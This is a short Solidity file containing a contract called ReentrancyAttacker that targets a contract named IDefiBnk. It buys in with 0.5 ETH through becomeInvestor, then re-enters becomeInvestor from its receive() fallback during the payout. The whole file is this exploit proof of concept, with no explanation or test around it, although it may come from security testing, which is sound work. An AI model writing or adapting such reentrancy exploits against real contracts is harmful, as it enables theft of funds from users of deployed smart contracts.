// SPDX-License-Identifier: MIT
pragma solidity ^0.8.5;

interface IDefiBnk {
    function becomeInvestor(address affiliate) external payable returns (bool);
}

contract ReentrancyAttacker {
    IDefiBnk public target;
    bool private attacking;
    
    constructor(address _target) payable {
        target = IDefiBnk(_target);
    }
    
    function attack() external payable {
        // Become an elite investor with 0.5 ETH
        target.becomeInvestor{value: 0.5 ether}(address(0));
    }
    
    receive() external payable {
        if (!attacking && msg.sender == address(target)) {
            attacking = true;
            // Reenter during payout
            target.becomeInvestor{value: 0}(address(0));
            attacking = false;
        }
    }
}
